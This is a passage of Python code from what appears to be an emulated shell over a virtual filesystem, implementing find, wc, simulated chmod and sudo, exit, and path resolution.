    def _find_walk(self, path: str, pattern: str, results: List[str]) -> None:
        """Recursively walk the virtual filesystem for find."""
        entries = self.fs.listdir(path)
        if entries is None:
            return
        for entry in entries:
            full = path.rstrip("/") + "/" + entry if path != "/" else "/" + entry
            if not pattern or self._fnmatch(entry, pattern):
                results.append(full)
            if self.fs.isdir(full):
                self._find_walk(full, pattern, results)

    @staticmethod
    def _fnmatch(name: str, pattern: str) -> bool:
        """Simple shell wildcard matching (``*``, ``?``)."""
        import fnmatch
        return fnmatch.fnmatch(name, pattern)

    def wc(self, args: List[str]) -> str:
        """Word count for virtual files."""
        files: List[str] = []
        for a in args:
            if not a.startswith("-"):
                files.append(a)

        if not files:
            return "wc: missing file operand\n"

        total_lines = 0
        total_words = 0
        total_chars = 0
        output = ""
        for fname in files:
            path = self._resolve_path(fname)
            content = self.fs.readfile(path)
            if content is None:
                output += f"wc: {fname}: No such file or directory\n"
                continue
            lines = content.splitlines()
            n_lines = len(lines)
            n_words = sum(len(line.split()) for line in lines)
            n_chars = len(content)
            total_lines += n_lines
            total_words += n_words
            total_chars += n_chars
            output += f"{n_lines:6d} {n_words:6d} {n_chars:6d} {fname}\n"

        if len(files) > 1:
            output += f"{total_lines:6d} {total_words:6d} {total_chars:6d} total\n"
        return output

    def chmod(self, args: List[str]) -> str:
        """Fake chmod — just pretend to change permissions."""
        _ = args
        return ""

    def sudo(self, args: List[str]) -> str:
        """Fake sudo — re-dispatch the command if possible."""
        if not args:
            return "usage: sudo command\n"
        return self._dispatch(args[0].lower(), args[1:], "sudo " + " ".join(args))

    def exit(self, args: Optional[List[str]] = None) -> str:
        """Exit the shell."""
        _ = args
        self._running = False
        return "logout\n"

    # ------------------------------------------------------------------
    # Helpers
    # ------------------------------------------------------------------

    def _resolve_path(self, path: str) -> str:
        """Resolve a potentially relative path to an absolute virtual path.

        Handles ``~``, ``.``, ``..``.
        """
        if path.startswith("~"):
            home = f"/home/{self.username}"
            if path == "~":
                return home
            return home + "/" + path[2:].lstrip("/")
        if path.startswith("/"):
            return self.fs._normalize(path)
        return self.fs._normalize(self.cwd + "/" + path)
